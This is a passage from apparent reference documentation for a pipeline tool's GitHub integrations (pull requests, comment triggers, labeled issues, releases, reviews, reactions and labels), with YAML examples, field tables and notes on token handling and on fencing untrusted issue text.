          test -f pr/pr.pending_review.json && draft=$(grep -o '"body":"[^"]*"' pr/pr.pending_review.json)
          echo "sent: ${sent}draft: $draft"
        assert:
          stdout: 'sent: "state":"COMMENTED" "state":"APPROVED" draft: "body":"half written"'
    assert:
      execution: [pr, read]
      outcome: succeeded
```

`pr.reviews.json` is every submitted review, as GitHub's objects, oldest first. `pr.pending_review.json` is the token user's own draft, kept apart from them: GitHub lists a draft to its author alone, and a step that hands `pr.reviews.json` to something public must never publish a review its author has not sent. Anybody else's draft is never listed. Both are read at the get, not at the commit, so they are as of the first fetch of the version: the resource cache keeps that fetch for it, and a review sent afterwards arrives with the next push. The listing stops at 1000 reviews.

#### `checkout: git`: a repository to run git in

The tree GitHub archives has no history, so `git merge-base`, `git diff origin/main...HEAD` and a push from it are impossible. `checkout: git` lays down a git repository instead, cloned by steps from the repository GitHub names for the pull request:

- `HEAD` is the version's commit, detached;
- `origin/<base>` is the base branch as of the get;
- the history reaches the merge base of the two and, as far as GitHub's count of commits on each side allows, no further, so a large repository costs what the pull request touches. A base branch that moved between the count and the fetch deepens to full history rather than stop short;
- the metadata files are written beside the tree as usual and listed in `.git/info/exclude`, so `git status` is clean and `git add -A` leaves them out;
- the commit is fetched by id, then through `refs/pull/<number>/head` when a server refuses that. GitHub keeps every pull request's head there, a fork's included, so a pull request from a fork needs no access to the fork.

The clone runs the `git` binary on the machine steps runs on, or in an image when `resource_types:` names the type with only `image:` ([as `git` does](#running-it-in-an-image)), under the built-in [`git`](#the-built-in-git-type) type's rules: nothing of the operator's git configuration, credential helpers or ssh is read, nothing prompts, and the token is the one `token_env` names. It is sent as a header scoped to the clone URL and written nowhere, so `.git/config` holds no credential and a later step's `git fetch` in the repository is unauthenticated: give it a token of its own, as a [`git`](#the-built-in-git-type) put does.

```yaml github=checkout-git
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      checkout: git

jobs:
  - name: review
    plan:
      - get: pr
        trigger: true
        version: every
      - task: changed
        inputs: [pr]
        run: |
          cd pr
          base=$(git merge-base HEAD origin/main)
          test "$base" = "$(cat pr.mergebase)"
          test -z "$(git status --porcelain)"
          echo "changed: $(git diff --name-only "$base" HEAD)"
        assert:
          stdout: "changed: feature.txt"
    assert:
      execution: [pr, changed]
      outcome: succeeded
```

##### On a worker

A `checkout: git` in an image is the one part of a GitHub get that runs a command, so it is the one part `tags:` can move. Placed, by the resource's `tags:`, the get's own, an enclosing job's or `do:`'s, or `steps web --default-tag`, the clone runs in the type's image on that worker, and the metadata files are written into the same tree there. The repository goes from GitHub to the worker and stays there for the next step placed on it, [as any placed get's tree does](infra.md#remote-workers-tags); it never passes through the machine steps runs on.

What stays here: the check, and the requests that fetch `pr.json`, the diff and the rest of the metadata. They are steps' own calls to GitHub's API, made from this process wherever the clone goes, so a poll of a tagged resource dials no worker. The token goes to the worker only for the clone, as the same header scoped to the clone URL, set in the clone's container environment and written nowhere in the tree.

```yaml github=checkout-git noexec=docker
resource_types:
  - name: github-prs
    image: concourse/git-resource   # git, tar and sh

resources:
  - name: pr
    type: github-prs
    tags: [builder]                 # the clone runs on the worker --worker builder=... names
    source:
      repo: acme/app
      checkout: git

jobs:
  - name: review
    plan:
      - get: pr
      - task: changed
        tags: [builder]
        image: concourse/git-resource
        inputs: [pr]
        run: cd pr && git diff --name-only "$(cat pr.mergebase)" HEAD
```

A placed clone needs an image, which needs a worker that runs containers (`local:`, `docker+ssh://`, `aws://`, `gcp://`, `do://`, `fly://`). The image needs `git`, `sh` and `tar` (the metadata files go into the tree as one archive); its `ENTRYPOINT` is not run. The default tree checkout and a `checkout: git` with no image are fetched by steps itself and cannot be placed: a tag on them is refused at load. Each placed get clones afresh; a warm worker does not yet reuse the previous clone.

**Being assigned is a trigger.** An assignment brings a pull request into the filtered set, which makes it a version the resource has never seen:

```yaml github=assigned
resources:
  - name: assigned
    type: github-prs
    source:
      repo: acme/app
      assignee: "@me"
      author: alice
      checkout: false                  # metadata only
      token_env: GH_TOKEN              # the default, shown; name another variable to act as someone else
      endpoint: https://api.github.com # the default

jobs:
  - name: pick-up
    plan:
      - get: assigned
        trigger: true
        version: every
      - task: announce
        inputs: [assigned]
        run: echo "picking up $(cat assigned/pr.url)"
        assert:
          stdout: "picking up https://github.example/acme/app/pull/42"
    assert:
      execution: [assigned, announce]
      outcome: succeeded
```

The check is one GraphQL search per poll, because the filters a pipeline asks about are search qualifiers and nothing else: GitHub's pull request listing filters on none of them.

### `github-comments`: a comment as a trigger

```yaml github=comment-command
resources:
  - name: command
    type: github-comments
    source:
      repo: acme/app
      author: [alice, carol]         # either of them; one login needs no list
      body: '^/steps\s+review\b'
      labels: [ready-for-review]     # only on pull requests carrying it
      kinds: [conversation, review]  # the default; add issue for comments on issues
      checkout: true                 # the default: the pull request's tree comes with it
      token_env: GH_TOKEN            # the default
      endpoint: https://api.github.com # the default

  - name: answer
    type: github-pr-review
    source:
      repo: acme/app

jobs:
  - name: act
    plan:
      - get: command
        trigger: true
        version: every
      - task: respond
        inputs: [command]
        outputs: [reply]
        run: |
          echo "asked by $(cat command/comment.author) on #$(cat command/pr.number): $(cat command/comment.body)" | tee reply/body.md
          test -f command/README.md
        assert:
          stdout: "asked by carol on #42: /steps review please"
      - put: answer
        inputs: [command, reply]
        params:
          body_file: reply/body.md
          from: command              # the input whose version names the pull request
          event: pending             # a draft only you can see, until you submit it
    assert:
      execution: [command, respond, answer]
      outcome: succeeded
```

| `source:` field | required | meaning |
|---|---|---|
| `repo` | yes | `owner/name` |
| `author` | no | who wrote it: one login, or a list of logins any of which may have. Compared without regard to case as GitHub compares logins; `@me` is the token's own user. `github-prs` and `github-issues` take one login only, since theirs is a search qualifier |
| `body` | no | an [RE2](https://github.com/google/re2/wiki/Syntax) pattern the text must contain a match for; `^` anchors it to the start |
| `kinds` | no | `conversation` (a pull request's timeline), `review` (inline, on a line of its diff), `issue` (an issue's timeline); default the first two |
| `checkout` | no | `false` skips the pull request's tree, `git` makes it a git repository as for `github-prs`; default `true`. An issue has no tree |
| `labels` | no | labels that must all be on the issue or pull request the comment sits on, compared without regard to case as GitHub compares label names |
| `skip_reacted` | no | a reaction (`+1`, `-1`, `laugh`, `confused`, `heart`, `hooray`, `rocket`, `eyes`) that, left by the token's own user, marks a comment done: it is not reported |
| `include` | no | what around the comment a get also writes: `conversation`, `review_comments`, `reviews`, each as `<name>.json`; default none |
| `token_env`, `endpoint` | no | as for `github-prs` |

A get writes `comment.json`, `comment.body`, `comment.id`, `comment.kind`, `comment.author` and `comment.url`. A comment on a pull request brings the pull request with it, every `pr.*` file above plus its tree, because a get cannot be told which pull request to fetch by another get's output. A comment on an issue writes `issue.json` and `issue.number` instead.

**A command is bound to the pull request's head when a check first sees it.** The check reads that head and keeps it in the version as `sha`, and the get lays down exactly that commit, with `pr.sha`, `pr.diff` and `pr.mergebase` to match. A build that waited in the queue, a replay and a later job taking the version through `passed:` all get the same tree, and a commit pushed after the command was seen is not built under it. That matters most with `author`: the comment is what authorizes the work, and without the binding anyone who can push to the branch could have their commit built under a trusted person's command. **A daemon does not build a pull request command older than the resource.** When `steps web` first meets the resource, or meets it again after its `type` or `source` was edited (which empties its version history), commands written earlier are still listed, and "the head when a check first sees it" would be the head as it is now: commits pushed since, built under a command given before them. So a pull request comment last written at or before the pipeline was set, or its source last changed, is not reported, and asking again is writing the command again (an edit counts). Comments on issues have no head and are reported as ever. `steps run` and `steps test` from a terminal are somebody asking for what is there now, and still build the newest command they find. Times are compared to the second, the daemon's clock against GitHub's, so a command written in the same second as the set is left out, and a daemon whose clock runs ahead leaves out that much more. **The limit is the gap before the check.** GitHub does not say where a pull request's head was when a comment was written, so the head recorded is the one the check finds: a push that lands between the comment and the next check is what the command is bound to. Editing a comment makes a new version, bound to the head the check finds then.

`pr.json` is still the pull request as it is at the get, so its `head.sha` against `pr.sha` says whether the branch has moved since. With `checkout: false` no tree comes, and a step that fetches the branch itself gets whatever is there now unless it checks out `pr.sha`. A commit that can no longer be fetched, force-pushed away or on a fork since deleted, fails the get naming it rather than fetching the head that replaced it; a new comment is bound to the head it finds. Reading the head costs one request per pull request a check, however many new commands it holds, and none for a comment already in version history or on an issue. A version recorded before versions held `sha` is still fetched at the head as it is at the get.

**An inline comment arrives with its thread.** `thread.json` is the review thread the comment was written in, as GitHub's comment objects: the thread's first comment, then every reply in the order they were written, the fetched comment among them. A command written as a reply says "this" about whatever the first comment said, and `comment.json` alone carries none of it. GitHub has no listing of one thread, so the get reads the pull request's inline comments and keeps the thread's; past 1000 of them the rest are not read. A conversation or an issue is not threaded, so a comment there writes no `thread.json`.

**`include` opts a get into what surrounds the comment.** A command like "the comments above are a problem elsewhere too, right?" is about comments it does not sit beside: a conversation comment pointing at inline ones, or at a review's verdict. `conversation.json` is the pull request's or issue's conversation, `review_comments.json` every inline comment on the pull request, and `reviews.json` the summaries reviewers submitted, each as GitHub's objects, oldest first, read as they are at the get and so including anything written after the command. The token user's own unsubmitted draft, which GitHub lists to that user alone, is left out: a bot answering in public would publish a review its author has not sent. Each listing stops at 1000 entries. An issue has no diff and no reviews, so it writes `conversation.json` alone. Nothing is read unasked, since every listing is pages of requests a bot that only reads its own command does not need.

```yaml github=included
resources:
  - name: command
    type: github-comments
    source:
      repo: acme/app
      body: '^/steps\s'
      checkout: false
      include: [conversation, reviews] # review_comments too, for every inline comment

jobs:
  - name: answer
    plan:
      - get: command
        trigger: true
      - task: read
        inputs: [command]
        run: |
          echo "$(grep -o '"body"' command/conversation.json | wc -l | tr -d ' ') comments, review said $(grep -o '"body":"[^"]*"' command/reviews.json)"
        assert:
          stdout: '2 comments, review said "body":"Two blocking, see inline."'
    assert:
      execution: [command, read]
      outcome: succeeded
```

**The version is `{id, kind, number, updated}`, and `sha` as well for a comment on a pull request**. `updated` is there on purpose, against the usual rule that a version carries identity only. The text is the payload here, so a comment edited from one instruction to another is new work, and an edit that stops matching `body` is not. It is also the [cursor](#the-check-cursor): each check asks GitHub only for comments written since five minutes before the newest version it last reported, newest first, one page when there is no cursor yet. The five minutes are because GitHub can list a comment a little after a newer one: asked from the cursor exactly, a comment that showed up late would sit behind it for good. What the overlap reports again is already in [version history](#version-history), which records a version once, so it starts no second build. A pull request's head may have moved by then, so the check reports a comment already in that history exactly as it was first recorded, `sha` included, rather than as a second version at the newer head. Every page is a conditional request, and GitHub answers an unchanged listing without charging the rate limit, so a quiet repository costs nothing to poll. Inline review comments and the rest are two separate listings, so a check watching both reads them until two rounds in a row agree: read once each, a comment landing in the first after it was read could be older than one the second shows, and the cursor would pass it for good. The second round is conditional too, and a check whose listings never settle fails rather than guess, so the next one tries again. Review summaries, the text a reviewer writes when submitting, are not watched: GitHub has no listing of them across a repository.

A pipeline that comments as the same user it watches must make sure what it posts cannot match `body`, or its own reply is the next build.

**`skip_reacted` makes a mark on GitHub the record of what is done.** The cursor keeps a running daemon from reporting a comment twice, but the cursor lives in the state database, and a check with no cursor reads a page of recent comments and builds the newest of them. That is a command already answered — a deploy, a model run, a reply — run again because a file was deleted. A reaction the job leaves on its comment outlasts any database, so a comment carrying `skip_reacted` from the token's own user is not reported at all. Put it on with a [`github-reaction`](#github-reaction-marking-a-comment) put as the job's last step. Only the token's own user counts, because anybody can react with anything.

It stays cheap. A comment is looked at only after it has passed `author` and `body`, and only when GitHub's own summary on it counts at least one of that reaction; only then are its reactions of that kind listed, to see whose they are, as a conditional request like every other page. A lookup that fails fails the check, since reporting a done comment as new is exactly what the field is there to prevent. While every comment on a cursorless first page carries the mark, the check reports nothing and so keeps no cursor, and each poll reads that page again until a new command arrives.

**A reaction does not change a comment's `updated`.** Adding the mark makes no new version, so marking a comment never triggers the job again. Removing it does not bring the comment back by itself either: with a cursor, the check asks only for comments written since five minutes before the newest version it reported, so an older comment is not among them, and one inside those five minutes is already in version history. It is work again when it is edited, which is a new version anyway, or when a check with no cursor finds it on its first page.

**`labels` narrows the trigger to the issues and pull requests that carry them**, which is how a pipeline answers `/factory fix` on its own pull requests and nowhere else. On an issue, the issue's own labels are the ones that count. A comment does not say how its issue or pull request is labeled, so the check reads each one a comment sits on, once a check however many comments it holds, and only for a comment that has already passed `author` and `body`. It does so before `skip_reacted` looks, so a comment the labels refuse never has its reactions listed. The read is a conditional request like every other page. A read that fails fails the check, since reporting a comment the filter would have refused starts work nobody asked for.

**A command written before its issue or pull request carried the labels stays refused.** A command is an instruction given at a moment, and at that moment it did not qualify, so labeling afterwards does not reach back. The check keeps no list of what it refused: a label that goes on within the five-minute look-back lets the next check report the comment, since it is listed again; after that, the comment is work again only when it is edited, or when a check with no cursor finds it on its first page. To act on an older command once the label is on, write it again.

### `github-issues`: a labeled issue as a trigger

An issue list doubles as a queue: a person labels an issue `self-build`, and a pipeline picks it up, plans it, and builds it. `github-issues` finds every open issue that matches its filters:

```yaml github=labeled-issue
resources:
  - name: issue
    type: github-issues
    source:
      repo: acme/app
      labels: [self-build]
      author: alice
      assignee: "@me"                  # quoted: @ cannot start a plain YAML value
      comment_authors: collaborators   # a get keeps only the comments of people with a hand in the repo
      token_env: GH_TOKEN              # the default
      endpoint: https://api.github.com # the default

  - name: state
    type: github-label
    source:
      repo: acme/app

  - name: reply
    type: github-pr-comment
    source:
      repo: acme/app

jobs:
  - name: plan
    plan:
      - get: issue
        trigger: true
        version: every                 # one build per issue, and per relabel
      - put: claimed
        resource: state
        inputs: [issue]
        params:
          add: [factory:planning]      # not a filter label, so marking the issue starts no build
      - task: read
        inputs: [issue]
        outputs: [notes]
        run: |
          echo "planning #$(cat issue/issue.number): $(cat issue/issue.title), $(grep -c '^## Comment by' issue/issue.md) comment(s)" | tee notes/body.md
        assert:
          stdout: "planning #4: Plan the cache, 2 comment(s)"
      - put: reply
        inputs: [issue, notes]
        params:
          body_file: notes/body.md     # posted on issue #4
    assert:
      execution: [issue, claimed, read, reply]
      outcome: succeeded
```

| `source:` field | required | meaning |
|---|---|---|
| `repo` | yes | `owner/name` |
| `labels` | no | labels that must all be on it; also what the version's `labeled_at` is read from |
| `author` | no | who opened it |
| `assignee` | no | someone it is assigned to |
| `comment_authors` | no | `collaborators`: a get keeps only comments by the repository's owner, a member of its organization, or a collaborator. Unset, comments by anyone |
| `token_env`, `endpoint` | no | as for `github-prs` |

`@me` in `author` or `assignee` is the token's own user. Pull requests never match, though GitHub files them as issues too. The check is one GraphQL search per poll, as for `github-prs`, and reports issues oldest first by number.

**The version is `{number, labeled_at}` when `labels` is set, and `{number}` when it is not.** `labeled_at` is when one of the filter labels last went on the issue. That is a deliberate departure from Concourse, whose versions name a thing and nothing about it, made for the same reason [`github-comments`](#github-comments-a-comment-as-a-trigger) carries `updated`: here the label is the request for work. So **taking a filter label off and putting it back asks for the work again**: it makes a new `labeled_at`, so a new version, so a new build, which is how a person retries a failed run from GitHub's own page without touching steps. Any other label changes nothing: a pipeline that marks its progress with [`github-label`](#github-label-state-labels-on-an-issue-or-pull-request) state labels such as `factory:planning` does not trigger itself. Editing the issue or commenting on it is not a new version either. Labels are matched without regard to case, as GitHub matches them. The check reads the last hundred times any label went on an issue; one relabeled more often than that since its filter label went on loses `labeled_at` and comes back as a new version once.

A get writes no tree, since an issue has none, only these:

| file | what it holds |
|---|---|
| `issue.json` | the issue, as GitHub's API describes it |
| `issue.number`, `issue.title`, `issue.url` | its number, title and page |
| `issue.comments.json` | every comment on it that `comment_authors` keeps, oldest first, as GitHub's API describes them |
| `issue.md` | the issue to read: `# <title> (#<number>)`, its page, its body, then each of those comments under `## Comment by <login>, <created_at>`, with the body and every comment fenced |

`issue.md` carries the discussion because a decision recorded in a comment after the issue was filed is part of what the work must do, and a plan built from the body alone builds the option the discussion rejected. **A get fetches the issue as it is now**, whichever version it is handed: an issue has no commit to pin it to, so a replay or a later job sees today's title, body and comments. Under a durable `--workspace-root` the [resource cache](workspace.md#cross-build-resource-cache) is on, so a version already fetched is not fetched again, so a later job sees the issue as it was when the version was first fetched instead.

**What people typed is fenced, and the comments are anyone's unless `comment_authors` says otherwise.** `issue.md` is usually handed to an agent as its task, and on a repository the public can comment on, a comment is text from a stranger. So the body and each comment sit inside a tag drawn at random by each get, which nothing they typed can close:

```text
# Plan the cache (#4)

https://github.com/acme/app/issues/4

Text between <untrusted-k3v9q2xw7hd4m8tz> and </untrusted-k3v9q2xw7hd4m8tz> is what a person typed into the issue, quoted as written: a heading inside it is theirs, not this file's.

<untrusted-k3v9q2xw7hd4m8tz>
It should key on content.
</untrusted-k3v9q2xw7hd4m8tz>

## Comment by bob, 2026-10-01T09:30:00Z

<untrusted-k3v9q2xw7hd4m8tz>
Use the digest.
</untrusted-k3v9q2xw7hd4m8tz>
```

A `## Comment by` line outside the tags is the file's own, and its login is the one GitHub recorded; one inside them was typed by whoever the heading above it names, so a comment cannot speak as a maintainer. A title is put on one line for the same reason. The tag differs from get to get, so match it as `untrusted-[a-z0-9]{16}` and never by value; `grep -c '^## Comment by'` over the whole file also counts a line a person typed, and `issue.comments.json` is the place to count from. The fence says who wrote a line, not whether to do what it says: with `comment_authors` unset, every comment by anyone is still in the file. `comment_authors: collaborators` drops, from `issue.md` and `issue.comments.json` both, every comment GitHub does not mark as written by the repository's owner, a member of the organization that owns it, or a collaborator (its `author_association`). The issue's own body stays whoever opened it, since the filter label is what vouches for that. A comment by someone who has merely contributed before is dropped, and so is the pipeline's own if its token belongs to none of the three.

A `github-pr-comment` put handed a `github-issues` get posts on that issue, as above: the type is named for pull requests, but GitHub files the comment under the issue either way, and a `github-label` put labels it the same way.

### `github-releases`: a project's releases

`github-releases` follows a repository's GitHub releases, as Concourse's [github-release](https://github.com/concourse/github-release-resource) resource does, with Concourse's filters, defaults and order. A pipeline that pins a dependency watches the upstream project's releases with it, and a new one is the trigger:

```yaml github=node-releases
resources:
  - name: node
    type: github-releases
    source:
      repo: acme/app
      semver_constraint: "~24"         # one major line: 24.x, nothing older or newer
      token_env: GH_TOKEN              # the default
      endpoint: https://api.github.com # the default

jobs:
  - name: bump
    plan:
      - get: node
        trigger: true
      - task: read
        inputs: [node]
        run: echo "bump to $(cat node/version) at $(cat node/commit_sha)"
        assert:
          stdout: "bump to 24.22.3 at c0ffee0000000000000000000000000000000003"
    assert:
      execution: [node, read]
      outcome: succeeded
```

Here the repository has releases on three major lines, a release candidate, a draft, and `v27.0.0-alpha.0.1.1`, an alpha GitHub was not told is a pre-release; `~24` keeps the 24.x finals alone, and the newest of them is `v24.22.3`.

| `source:` field | required | meaning |
|---|---|---|
| `repo` | yes | `owner/name` |
| `tag_filter` | no | an RE2 pattern a release's tag must match; its **last** capture group is the version, or the whole match when it has none. `^v?([^v].*)` when unset: an optional leading `v`, then the version |
| `version_template` | no | builds the version from `tag_filter`'s groups instead: `$1.$2.$3`, `${major}`. steps' own, below |
| `order_by` | no | `version` (the default): by the version read from the tag; `time`: by when the release was published, or created for a draft |
| `semver_constraint` | no | keeps the releases whose version satisfies it, such as `~24`, `^1.2` or `>= 1.2, < 3`, in [Masterminds/semver](https://github.com/Masterminds/semver#checking-version-constraints)'s syntax; a version that is not semver is dropped |
| `release` | no | finds final releases; `true` when unset |
| `pre_release` | no | finds pre-releases too; `false` when unset. With `release: false`, pre-releases alone |
| `drafts` | no | finds drafts and nothing else; `false` when unset. Seeing them takes a token with push access |
| `token_env`, `endpoint` | no | as for `github-prs` |

`release: false` with `pre_release: false` is refused when the pipeline loads: it finds nothing. (Concourse's check finds everything under that pair, finals and pre-releases alike, which is not what anyone writing two falses means.)

**The check is Concourse's.** It lists the repository's releases, drops the ones the filters refuse, and sorts the rest oldest first: by version, compared the way Concourse compares them, so `v2` comes before `v10` and `1.0.0-rc.1` before `1.0.0`; or by time. With no [cursor](#the-check-cursor), which is every `steps run` and a daemon's first poll, it reports the newest release alone. After that it reports every release from the cursor's place on. So **a release that sorts below the newest one already seen is never reported**, however recently it was published: a resource following every Node release, with no constraint, does not build `v22.23.6` published after `v24.22.4`. Follow each line with its own resource and constraint when every line matters. Under `order_by: version` a tag the filter matches must still read as a version (digits and letters in dot-separated parts, an optional `-pre-release` and `+build`); one that does not is skipped. Every page of the listing is a conditional request, so an unchanged repository costs no rate limit, and the listing stops at 1000 releases, the newest.

**The version is `{id, tag, timestamp}`**, Concourse's shape: the release's id, its tag, and when it was published. The timestamp is the cursor `order_by: time` reads and does not change once a release is out; editing a release's notes is no new version.

A get writes Concourse's files, under Concourse's names, so a task ported from a Concourse pipeline reads them unchanged:

| file | what it holds |
|---|---|
| `tag` | the release's tag, `v24.22.3` |
| `version` | the version `tag_filter` (and `version_template`) read from it, `24.22.3` |
| `commit_sha` | the commit the tag points at, through an annotated tag; not written for a draft, whose tag need not exist yet |
| `body` | the release notes; not written when there are none |
| `timestamp` | when it was published, or created for a draft, in RFC 3339 |
| `url` | its page |
| `release.json` | the release, as GitHub's API describes it |

The get finds the release by its id and, when that id is gone, by its tag, so a release deleted and published again under the same tag is still the version's release. It downloads no assets and no source archive yet: Concourse's `globs`, `include_source_tarball` and `include_source_zip` are get `params:`, and no built-in get takes `params:` here.

#### `version_template`: a version spelled in pieces

Some projects spell one version two ways. ruby/ruby tags `v4.0.10`, and before 4.0 `v3_4_13`. Concourse's version is one capture group, and no single group can turn `3_4_13` into `3.4.13`: the default filter reads it as one word, which is no semver, so `semver_constraint` drops it, and which sorts above every number, so `v3_4_9` would be the newest Ruby. `version_template` joins the groups instead, `$1.$2.$3` as Go's `Regexp.Expand` reads it (`${1}` where a letter or digit follows):

```yaml github=ruby-releases
resources:
  - name: ruby
    type: github-releases
    source:
      repo: acme/app
      tag_filter: '^v(\d+)(?:\.|_)(\d+)(?:\.|_)(\d+)$'   # 4.0.10 or 3_4_13
      version_template: "$1.$2.$3"
      semver_constraint: "~3.4"

jobs:
  - name: bump
    plan:
      - get: ruby
        trigger: true
      - task: read
        inputs: [ruby]
        run: echo "$(cat ruby/tag) is $(cat ruby/version)"
        assert:
          stdout: "v3_4_13 is 3.4.13"
    assert:
      execution: [ruby, read]
      outcome: succeeded
```

`v3_4_9` and `v3_4_13` both read as 3.4.x, and 13 is newer than 9. The filter's anchors keep `v4.1.0-preview1` out, and the constraint keeps the 4.0 line out. A template naming a group the filter does not have is refused when the pipeline loads, since every tag would read as the same version. With no template, a filter's last group is the version, as in Concourse.

**Pre-releases, newest first by time.** `order_by: time` with `release: false` follows a project's release candidates in the order they were cut, whatever their versions:

```yaml github=node-releases
resources:
  - name: candidate
    type: github-releases
    source:
      repo: acme/app
      order_by: time
      release: false
      pre_release: true
      drafts: false                    # the default; true finds drafts alone

jobs:
  - name: try
    plan:
      - get: candidate
        trigger: true
      - task: read
        inputs: [candidate]
        run: cat candidate/tag
        assert:
          stdout: "v24.23.0-rc.1"
    assert:
      execution: [candidate, read]
      outcome: succeeded
```

### `github-pr-comment` and `github-pr-review`: publishing

Both take `repo`, `token_env` and `endpoint` in `source:` and nothing else, and find which pull request a put is about in its inputs: the one input whose version names a pull request, which every `github-prs` and `github-comments` get's does, and a `github-issues` get's names an issue the same way. `params.from` picks one when several do, and `params.number` names one outright for a put with none:

```yaml github=post-fixed
resources:
  - name: tracking
    type: github-pr-comment
    source:
      repo: acme/app
      token_env: GH_TOKEN              # the default; name another variable to post as someone else
      endpoint: https://api.github.com # the default

  - name: verdict
    type: github-pr-review
    source:
      repo: acme/app

jobs:
  - name: report
    plan:
      - task: summarize
        outputs: [report]
        run: |
          echo "all green" > report/body.md
          echo '[{"path": "app/a.rb", "line": 12, "body": "nice guard"}]' > report/comments.json
      - put: tracking
        inputs: [report]
        params:
          body_file: report/body.md
          number: "42"
      - put: verdict
        inputs: [report]
        params:
          body_file: report/body.md
          number: "42"
          event: approve
          comments_file: report/comments.json   # each comment on its line of the diff
    assert:
      execution: [summarize, tracking, verdict]
      outcome: succeeded
```

| `params:` field | put | meaning |
|---|---|---|
| `body_file` | both | the text to post, a path inside the put's inputs; an empty file is refused, since posting nothing is how a step that wrote nothing would otherwise look |
| `from` | both | the input whose version names the pull request, when more than one does; with `in_thread`, the `github-comments` get whose comment it answers |
| `number` | both | the pull request, when no input names it; not with `in_thread` |
| `in_thread` | `github-pr-comment` | `true` answers the comment a `github-comments` get fetched where it was written: an inline comment in its thread, any other kind in the conversation |
| `event` | `github-pr-review` | `comment` (the default), `approve`, `request_changes`, or `pending` |
| `comments_file` | `github-pr-review` | a JSON array of comments on lines of the diff, posted in the same review: `[{"path": "app/a.rb", "line": 12, "body": "..."}]`, with `start_line` for a range and `side: LEFT` for a removed line; an empty array posts the body alone |

`github-pr-comment` posts to the pull request's conversation, or with `in_thread` to an inline comment's thread, as below. `github-pr-review` posts a review on the commit its input fetched when the input is a `github-prs` get, or the head a comment was first seen at when it is a `github-comments` get, so a push after the fetch does not move the review onto code nobody read. **`event: pending` drafts a review only the token's user can see** until they submit it, and replaces that user's own earlier draft, since GitHub allows one per user per pull request, so a new push's draft takes the old one's place. **Every other event discards that user's draft too**, because GitHub refuses any review from a user who has one: an approval given on a person's say-so lands over the draft an earlier review job left rather than failing beside it. Nobody else's draft is touched. GitHub refuses an approval or a change request from a pull request's own author; post a comment there instead.

**`comments_file` puts each comment on its line**, so the author reads it beside the code instead of looking a `path:line` up. `line` is the line in the file, not a position in the diff. The file is read and checked before anything is sent, unknown fields included, so a `file:` written for `path:` fails the put by name, and a put never deletes the last draft only to fail on the next. Whether a line is in the diff is GitHub's call, since only it knows which lines a review may sit on, and it refuses the whole review if one is not: check the lines against `pr.diff` in a task before the put when a model chose them.

**`in_thread: true` answers a comment where it was asked.** A command written on a line of the diff gets its answer in that line's thread, beside the code, rather than in a conversation the asker has to go and find:

```yaml github=thread
resources:
  - name: question
    type: github-comments
    source:
      repo: acme/app
      body: '^/steps\s+explain\b'
      checkout: false

  - name: answer
    type: github-pr-comment
    source:
      repo: acme/app

jobs:
  - name: explain
    plan:
      - get: question
        trigger: true
        version: every
      - task: write
        inputs: [question]
        outputs: [reply]
        run: |
          echo "looking into $(cat question/comment.kind) comment $(cat question/comment.id)" | tee reply/body.md
        assert:
          stdout: "looking into review comment 702"
      - put: answer
        inputs: [question, reply]
        params:
          body_file: reply/body.md
          in_thread: true            # an inline comment's thread; the conversation for any other kind
          from: question             # optional here: question is the only input naming a comment
    assert:
      execution: [question, write, answer]
      outcome: succeeded
```

The comment comes from a `github-comments` input and nothing else, as for [`github-reaction`](#github-reaction-marking-a-comment): a put whose inputs hold no such get is refused at load, as is a `from` naming one that is not, and so is `number`, which names a pull request with no comment in it to answer. **Only an inline comment has a thread.** A pull request's conversation and an issue's are flat, so a comment there is answered in the conversation, exactly as without the flag. That is deliberate: a pipeline watching both kinds sets `in_thread` once and gets the right place for each. GitHub's reply route takes only a thread's first comment, while a command is as often written as a reply further down, so the put reads the comment first and answers under the comment that started its thread; the answer lands at the bottom of the same thread either way. The put's version is `{id, number}` with or without the flag: the comment it posted, and the pull request or issue it is on.

### `github-reaction`: marking a comment

A reaction is how a bot says "seen" and "done" on the comment that asked, without a reply in the conversation for every command. `github-reaction` puts one on, takes the token's own one off, or both in one put, on the comment a `github-comments` get fetched:

```yaml github=reaction
resources:
  - name: command
    type: github-comments
    source:
      repo: acme/app
      author: alice
      body: '^/steps\s+deploy\b'
      checkout: false
      skip_reacted: rocket           # the done mark, when the token's own user left it

  - name: mark
    type: github-reaction
    source:
      repo: acme/app
      token_env: GH_TOKEN            # the default; whose reactions these are
      endpoint: https://api.github.com # the default

jobs:
  - name: deploy
    plan:
      - get: command
        trigger: true
        version: every
      - put: seen
        resource: mark
        inputs: [command]
        params:
          add: eyes                  # picked up, before the work starts
      - task: work
        inputs: [command]
        run: |
          echo "deploying for $(cat command/comment.author): $(cat command/comment.body)"
        assert:
          stdout: "deploying for alice: /steps deploy prod"
      - put: done
        resource: mark
        inputs: [command]
        params:
          add: rocket                # done, and the mark skip_reacted reads
          remove: eyes               # the token's own eyes; anybody else's stay
          from: command              # optional here: command is the only input naming a comment
    assert:
      execution: [command, seen, work, done]
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `add` | a reaction to put on: `+1`, `-1`, `laugh`, `confused`, `heart`, `hooray`, `rocket` or `eyes`. Quote `"+1"` and `"-1"`: unquoted, YAML reads them as numbers |
| `remove` | a reaction of the token's own user to take off, from the same set |
| `from` | the `github-comments` get whose comment this marks, when more than one input names one |

At least one of `add` and `remove` is required, and the set is GitHub's, not Slack's: `white_check_mark` is a load error naming the eight there are. **The comment comes from a `github-comments` input and nothing else**, so a put whose inputs hold no such get is refused at load, as is a `from` naming one that is not. The version carries the comment's kind as well as its id, and the kind picks the route: an inline review comment's reactions live under the pull request's comments, every other kind's under the issue's, and the same id on the wrong route is somebody else's comment or none.

**`add` goes before `remove`**, so a swap from `eyes` to `rocket` that fails halfway leaves both marks rather than neither, and a comment with no mark reads as one nobody picked up. **`remove` touches only the token user's own reaction**: the put lists that reaction on the comment, finds the one the token's user left, and deletes that one by id, so somebody else's `eyes` stays where they put it. **Marking twice is not an error.** GitHub answers an add that is already there with the reaction that is, and a remove finds nothing when it is already gone; both are the comment in the state asked for, which a replay or a resume always finds, the way `slack-reaction` reads `already_reacted`. Any other answer fails the put with GitHub's status, its words and the route.

A put's version is `{comment, add, remove}`, recorded in the reaction resource's own history and never in the comments one, which is why a mark cannot trigger anything.

### `github-label`: state labels on an issue or pull request

A label is how a pipeline shows where a piece of work is, so the issue list doubles as a board: `factory:queued`, then `factory:building`, then done. `github-label` puts labels on, takes them off, or both in one put, on the issue or pull request an input names:

```yaml github=label
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      labels: [ready-for-review]
      checkout: false

  - name: state
    type: github-label
    source:
      repo: acme/app

jobs:
  - name: build
    plan:
      - get: pr
